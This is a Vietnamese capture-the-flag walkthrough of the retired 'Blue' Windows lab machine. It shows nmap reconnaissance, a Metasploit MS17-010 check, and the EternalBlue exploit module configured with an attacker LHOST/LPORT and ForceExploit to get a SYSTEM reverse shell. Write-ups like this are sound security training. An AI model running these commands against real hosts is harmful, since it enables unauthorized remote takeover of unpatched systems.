# Blue

- **Loại:** Machine
- **OS:** Windows
- **Độ khó:** Easy
- **Trạng thái:** Retired

## Tóm tắt (Attack Path)

`Nmap (SMB 445)` → `Kiểm tra lỗ hổng MS17-010 (EternalBlue)` → `Khai thác trực tiếp qua Metasploit (SYSTEM shell)`

---

# 1. Reconnaissance

## 1.1 Nmap

Quét cổng và dịch vụ trên máy mục tiêu để xác định các dịch vụ đang mở (đặc biệt là SMB port `445`):

```bash
sudo nmap -Pn -sV -sC -oA nmap 10.129.14.253
```

![nmap-scan-1](images/nmap-scan-1.png)

![nmap-scan-2](images/nmap-scan-2.png)

# 2. Exploit

## 2.1 Metasploit — Kiểm tra MS17-010

Sử dụng module auxiliary của Metasploit để xác nhận mục tiêu có tồn tại lỗ hổng EternalBlue (`MS17-010`) hay không:

```text
msfconsole
use auxiliary/scanner/smb/smb_ms17_010
set RHOSTS 10.129.15.40
run
```

![smb-ms17-010-check](images/smb-ms17-010-check.png)

## 2.2 Khai thác EternalBlue

Sử dụng module `exploit/windows/smb/ms17_010_eternalblue` với tùy chọn `ForceExploit true` để bỏ qua bước kiểm tra tự động và khai thác trực tiếp, thu về shell quyền `NT AUTHORITY\SYSTEM`:

```text
use exploit/windows/smb/ms17_010_eternalblue
set RHOSTS 10.129.15.40
set LHOST 10.10.15.80
set LPORT 4444
set ForceExploit true # bỏ qua hoàn toàn bước kiểm tra tự động, khai thác trực tiếp luôn
run
```

![eternalblue-exploit-1](images/eternalblue-exploit-1.png)

![eternalblue-exploit-2](images/eternalblue-exploit-2.png)
